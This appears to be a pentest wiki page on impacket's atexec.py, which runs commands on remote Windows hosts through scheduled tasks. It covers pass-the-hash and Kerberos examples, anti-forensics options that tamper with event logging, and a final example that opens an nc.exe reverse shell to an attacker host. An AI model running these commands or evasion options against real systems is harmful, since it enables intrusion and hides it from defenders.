---
authors: ShutdownRepo
category: impacket
---

# atexec.py

[atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py) can be used to create and run an immediate scheduled task on a remote target via SMB in order to execute commands on a target system. It works only on version of Windows higher than Vista.&#x20;

The command to execute in the scheduled task must be provided to the script as a positional argument. The command's output can then be retrieved in a `.tmp` file with the same name as the scheduled task in `C:\Windows\Temp`.

## Theory

`atexec.py` runs commands through the **Task Scheduler** service (MS-TSCH, over SMB/RPC). It registers an immediate scheduled task, runs it, collects the output from a `.tmp` file in `C:\Windows\Temp` named after the task, then deletes the task. By default the task runs as **`SYSTEM`**. It requires Windows Vista or later.

## Commons

The required positional argument #1 is `[[domain/]username[:password]@]<targetName or address>` (e.g. `domain.local/user@dc01`, `domain/user:password@10.10.0.1`).

![](assets/impacket-positional-arg-with-target.png)
required positional argument format{.caption}

<!--@include: ./_auth-options.md-->

## Specificities

* positional argument #2: the command to execute (e.g. `whoami`, or `'powershell -c "..."'`).
* `-session-id ID`: run in the context of an existing logon session (no output, no `cmd.exe`).
* `-silentcommand`: run the command directly, without prepending `cmd.exe /C` (e.g. runs `C:\Windows\System32\hostname.exe` rather than `cmd.exe /C 'hostname'`). Reduces detection, but no output is retrieved.
* `-author-log VALUE`: poison the Author field of the Security event `4698` (scheduled-task creation) with an arbitrary value, to frustrate attribution (mutually exclusive with `-overflow`).
* `-overflow`: trigger a parsing edge case in the event logging of the created task (anti-forensics; mutually exclusive with `-author-log`).
* `-codec CODEC`: target output encoding. If output looks garbled, run `chcp.com` on the target, map the result via the [Python codecs table](https://docs.python.org/3/library/codecs.html#standard-encodings), and re-run with the matching codec (e.g. `cp850` on French systems).
* `-keytab`: Kerberos keys from a keytab file.

```bash
# with cleartext credentials
atexec.py 'DOMAIN'/'USER':'PASSWORD'@'target_ip' whoami

# pass-the-hash (with an NT hash)
atexec.py -hashes :'NThash' 'DOMAIN'/'USER':'PASSWORD'@'target_ip' whoami

# kerberos ticket in memory
atexec.py -no-pass -k 'DOMAIN'/'USER'@'target_ip' 'powershell -c "nc.exe attacker_ip 4545 -e cmd.exe"'
```
